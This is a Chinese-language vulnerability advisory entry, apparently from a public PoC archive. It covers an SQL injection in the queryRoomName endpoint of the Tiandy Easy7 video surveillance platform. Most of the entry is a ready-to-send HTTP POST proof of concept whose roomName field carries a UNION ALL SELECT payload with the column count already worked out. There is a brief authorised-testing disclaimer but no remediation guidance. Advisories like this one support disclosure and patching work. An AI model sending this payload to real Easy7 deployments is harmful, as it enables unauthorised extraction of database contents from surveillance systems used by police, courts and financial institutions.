---
title: 天地伟业Easy7 /Easy7/rest/inquestRoom/queryRoomName SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 天地伟业
product: 天地伟业Easy7
published: '2026-05-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/Q0XJ7Z753Ls1fZmE29euaWH3j1LOHTwLxbixRYsKG31xqwWkWAabNmKmkGU8EvkQm-X5bDBF0HOuZAHzUIbx8aBETJZa6y0eApE2XReI9zk629f9YRlsN5dh
references:
- https://mrxn.net/jswz/easy7-rest-inquestRoom-queryRoomName-sqli.html
- https://cn-sec.com/archives/5188370.html
- https://www.gm7.org/archives/91166
- https://cn-sec.com/archives/5199105.html
- https://mrxn.net/tag/SQL%E6%B3%A8%E5%85%A5
---

# 天地伟业Easy7 /Easy7/rest/inquestRoom/queryRoomName SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Q0XJ7Z753Ls1fZmE29euaWH3j1LOHTwLxbixRYsKG31xqwWkWAabNmKmkGU8EvkQm-X5bDBF0HOuZAHzUIbx8aBETJZa6y0eApE2XReI9zk629f9YRlsN5dh) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：天地伟业Easy7
- **收录日期**：2026-05-09
- **PoC 状态**：Public

## 描述

天地伟业Easy7是一款由天津天地伟业数码科技有限公司开发的视频监控管理平台，提供视频监控、报警管理、设备管理、视频智能分析等核心功能，支持多种品牌摄像头和安防设备的接入与统一管理，广泛应用于公安、交通、司法、教育、金融等行业的安防监控领域。天地伟业Easy7 /Easy7/rest/inquestRoom/queryRoomName 接口存在SQL注入漏洞，攻击者可通过roomName参数构造恶意的SQL语句，利用UNION ALL SELECT进行联合查询注入，获取数据库敏感信息。

## PoC

```http
POST /Easy7/rest/inquestRoom/queryRoomName HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 88
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Safari/605.1.15
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Cache-Control: max-age=0

roomName=' union all select md5(83447),2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18-- OuaM
```

独立文件：[`pocs/2026/2026_天地伟业easy7-easy7-rest-inquestroom-queryroomname-sql-注入漏洞.http`](../../pocs/2026/2026_天地伟业easy7-easy7-rest-inquestroom-queryroomname-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/easy7-rest-inquestRoom-queryRoomName-sqli.html
- https://cn-sec.com/archives/5188370.html
- https://www.gm7.org/archives/91166
- https://cn-sec.com/archives/5199105.html
- https://mrxn.net/tag/SQL%E6%B3%A8%E5%85%A5
